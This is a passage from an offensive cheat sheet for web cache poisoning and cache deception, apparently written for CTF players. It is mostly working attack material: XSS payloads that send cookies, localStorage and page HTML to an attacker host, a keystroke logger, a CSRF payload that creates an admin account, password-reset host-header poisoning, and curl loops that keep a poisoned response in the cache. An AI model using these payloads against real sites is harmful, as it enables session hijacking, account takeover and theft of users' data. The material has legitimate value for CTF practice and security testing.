### 7.4 CTF Bot Scenarios

Most CTF cache challenges involve an admin bot visiting a page:

```
# Scenario 1: Admin visits URL you provide → steal cookie
# Attack: poison a page the admin will visit with XSS payload

# Step 1: Identify what the bot visits (usually /, /home, /posts/[id])
# Step 2: Find unkeyed header reflected in response
# Step 3: Inject XSS via unkeyed header, cache it
# Step 4: Submit URL to bot (the normal URL, e.g., /)
# Step 5: Bot visits, gets poisoned response, XSS fires, exfils cookie

# XSS payload for cookie exfil (via cached page):
X-Forwarded-Host: evil.com
# evil.com/tracking.js contains:
fetch('https://ATTACKER/?c='+btoa(document.cookie))

# Scenario 2: Bot visits URL you control → embed iframe/link to victim's cache
# Attack: cache deception → exfil bot's data from cached response

# Step 3: Bot visits https://target.com/my-account/evil.js
# Cache stores bot's private my-account response under evil.js key
# You GET https://target.com/my-account/evil.js → bot's data

# Scenario 3: CSP blocks inline JS
# Use: X-Forwarded-Host to redirect JS file import
GET / HTTP/1.1
X-Forwarded-Host: evil.com
# Response: <script src="https://evil.com/bundle.js">
# CSP: script-src https://evil.com → evil.com is allowed!
# evil.com/bundle.js → your XSS payload
```

### 7.5 Hard Challenge Patterns (Real CTFs)

**Pattern 1: Strict cache with DOM gadget (PortSwigger expert):**
```
# Challenge: Cache only stores /path with specific Vary conditions
# Cache key includes Accept-Encoding + query params
# Solution:
# 1. Find DOM gadget: document.write(data.host) where data.host comes from
#    JSON parsed from a <script type="application/json"> tag
# 2. JSON generated from X-Forwarded-Host → injects into JSON
# 3. DOM gadget reads JSON → passes to document.write → XSS
# 4. Only triggers when Accept-Encoding matches (keyed)
# 5. Poison for specific UA/encoding that bot uses

# Key insight: indirect reflection via JSON → DOM
X-Forwarded-Host: evil.com\"},\"xss\":\"<img src=x onerror=alert(1)>
```

**Pattern 2: Cache poisoning via unkeyed cookie:**
```
# Cookie is unkeyed (Vary doesn't include Cookie)
# Cookie value reflected in response

GET / HTTP/1.1
Host: target.com
Cookie: featureFlag="><script>alert(1)</script>

# Cache stores poisoned response without Cookie in key
# All users (without cookie) get XSS
```

**Pattern 3: CORS cache poisoning:**
```
# Application reflects Origin header in ACAO (unkeyed):
GET /api/data HTTP/1.1
Host: target.com
Origin: https://evil.com

# Response:
Access-Control-Allow-Origin: https://evil.com    ← unkeyed, reflected
Access-Control-Allow-Credentials: true

# Cache stores: /api/data with ACAO: evil.com
# Legitimate user fetches /api/data → gets response with ACAO: evil.com
# evil.com can now cross-origin read the response!
```

**Pattern 4: Multi-step cache deception (hard):**
```
# Step 1: Identify sensitive endpoint
GET /api/v1/user/export → returns CSV with all user data

# Step 2: Find cache-able extension trick
GET /api/v1/user/export/x.csv
# Cache: .csv extension → stores!
# Backend: ignores /x.csv (REST wildcard) → serves /api/v1/user/export

# Step 3: Send URL to victim (admin bot):
https://target.com/api/v1/user/export/x.csv

# Step 4: Fetch cached response:
GET /api/v1/user/export/x.csv → victim's exported data
```

**Pattern 5: SECCON spanote / bfcache disk cache:**
```
# Browser disk cache (client-side cache) exploits
# Service Worker caches responses client-side
# Back/forward cache (bfcache) stores full page state

# Trick: inject into a page that gets stored in victim's disk cache
# Then serve it via cache to exfil data
# Works for: bi0sCTF 2024 Image Gallery type challenges

# Service Worker poisoning:
# If attacker can register SW for target.com scope
# SW intercepts ALL requests → full MitM on victim's browsing
```

**Pattern 6: Cache + Open Redirect + XSS (chained):**
```
# Open redirect: /redirect?url=//evil.com
# Normally 302 not cached, but:
GET /redirect?url=//evil.com HTTP/1.1
Host: target.com
X-Forwarded-Proto: https

# If app generates: Location: https://evil.com (from proto + url param)
# And if 301 is cached:
GET /redirect?url=//evil.com → 301 Location: https://evil.com (cached)
# All users hitting /redirect?url=//evil.com get redirected to evil.com
# XSS on evil.com executed in evil.com context (limited but possible)
```

---

## 8. Payload Delivery via Cache Poisoning

### XSS Payloads for Cache Poisoning Context

```javascript
// Cookie exfil (admin bot):
<script>fetch('https://ATTACKER/?c='+encodeURIComponent(document.cookie))</script>
<img src=x onerror="fetch('https://ATTACKER/?c='+btoa(document.cookie))">

// localStorage exfil:
<script>fetch('https://ATTACKER/?l='+btoa(JSON.stringify(localStorage)))</script>

// Full page exfil (for hidden flags in HTML):
<script>fetch('https://ATTACKER/?h='+btoa(document.documentElement.innerHTML))</script>

// Keylogger (persistent, if cached page kept alive):
<script>document.onkeypress=function(e){fetch('https://ATTACKER/?k='+e.key)}</script>

// CSRF from poisoned page:
<script>
fetch('/api/admin/create-user', {
  method: 'POST',
  credentials: 'include',
  headers: {'Content-Type':'application/json'},
  body: JSON.stringify({user:'hacker',role:'admin'})
})
</script>

// JavaScript file injection (X-Forwarded-Host → external JS):
// attacker.com/evil.js:
document.location='https://ATTACKER/?c='+document.cookie;
```

### Host Header Poisoning → Password Reset Poisoning

```http
# Target: password reset emails contain link with Host header value

POST /reset-password HTTP/1.1
Host: evil.com
X-Forwarded-Host: evil.com

email=victim@target.com

# Reset email sent: "Click here: https://evil.com/reset?token=XYZ"
# Victim clicks → token delivered to evil.com
# Not strictly cache poisoning but Host header injection
```

---

## 9. Quick Reference — One-Liners & Test Sequences

```bash
# STEP 1: Check if caching is present
curl -s -I https://target.com/ | grep -i "x-cache\|cf-cache\|age\|cache-control"

# STEP 2: Confirm cache hit (send twice, check X-Cache: hit)
for i in 1 2; do curl -s -I "https://target.com/?cb=test123" | grep -i x-cache; done

# STEP 3: Test X-Forwarded-Host reflection
curl -s "https://target.com/?cb=unique1" -H "X-Forwarded-Host: CANARY" | grep -i canary

# STEP 4: Full cache poison test (with buster)
curl -s "https://target.com/?cb=unique2" \
  -H "X-Forwarded-Host: evil.com" \
  -H "X-Forwarded-Scheme: https" \
  | grep -i evil

# STEP 5: Deploy actual poison (remove buster)
curl -s "https://target.com/" \
  -H "X-Forwarded-Host: ATTACKER_HOST" \
  | grep -i "x-cache"

# Test all unkeyed headers at once (Burp Param Miner equivalent):
for h in "X-Forwarded-Host" "X-Host" "X-Forwarded-Server" "X-HTTP-Host-Override"; do
  echo -n "$h: "
  curl -s "https://target.com/?cb=$RANDOM" -H "$h: CANARY_$h" | grep -c "CANARY"
done

# Cache deception test — check if dynamic page gets cached:
curl -s -I "https://target.com/my-account/test.js" | grep -i "x-cache\|cf-cache"

# Encoded path traversal test:
curl -s -I "https://target.com/static/%2e%2e/my-account" | grep -i "x-cache"
curl -s -I "https://target.com/static/%252e%252e/my-account" | grep -i "x-cache"

# Delimiter brute force (deception):
for d in ";" "?" "#" "%3b" "%3f" "%23" "%00" "%0a" "%09"; do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" "https://target.com/my-account${d}test.js")
  CACHE=$(curl -s -I "https://target.com/my-account${d}test.js" | grep -i x-cache)
  echo "$d → HTTP $CODE | $CACHE"
done

# Keep poisoning in loop (for CTF bot timing):
while true; do
  curl -s "https://target.com/" -H "X-Forwarded-Host: ATTACKER" -o /dev/null
  echo -n "."
  sleep 1
done
```

---

## 10. Tooling Commands

```bash
# Param Miner (Burp Extension) — unkeyed input discovery:
# Install: Burp → Extensions → BApp Store → Param Miner
# Usage: Right-click request → Extensions → Param Miner → Guess everything
# Key findings: Watch Extender output for "Found header: X-Forwarded-Host"

# Web Cache Vulnerability Scanner (WCVS):
git clone https://github.com/Hackmanit/Web-Cache-Vulnerability-Scanner
go build wcvs.go
./wcvs -u https://target.com -cb cachebuster -v

# Manual Burp workflow:
# 1. Proxy → HTTP History → find GET requests with X-Cache headers
# 2. Send to Repeater
# 3. Add ?cb=<random> to cache bust
# 4. Add X-Forwarded-Host: canary
# 5. Check response for "canary" reflection
# 6. Switch to XSS payload in header
# 7. Remove ?cb= param
# 8. Send twice → second response should be X-Cache: hit

# Test cache deception with authenticated session:
# 1. Log in as test user, get session cookie
# 2. Request sensitive page normally: GET /my-account
# 3. Request with extension: GET /my-account/x.css (still with auth cookie)
# 4. Check response: does it contain your private data?
# 5. If yes and X-Cache: miss → send it again
# 6. Response X-Cache: hit + same private data → VULNERABLE
# 7. Test in incognito (no cookie): GET /my-account/x.css → still get data? = win

# Burp Intruder for delimiter brute force (deception):
# Position: GET /my-account§§x.css
# Payload: list of delimiters from §4.3
# Match condition: response contains sensitive data string

# Interactsh for OOB (blind poisoning):
interactsh-client -v
# Use URL: https://YOUR_ID.oast.fun in X-Forwarded-Host
# Watch for incoming HTTP/DNS on your interactsh terminal

# HTTPx for quick cache header check across multiple endpoints:
echo "https://target.com/" | httpx -H "X-Forwarded-Host: canary" -match-string "canary"
```

---

*Built for high-level CTF use. Techniques include: PortSwigger research, "Gotta Cache 'em All" (Black Hat USA 2024), ChatGPT wildcard ATO writeup, SECCON bfcache challenges, bi0sCTF Image Gallery 1, and Intigriti CTF patterns. All payloads are for authorized security testing only.*
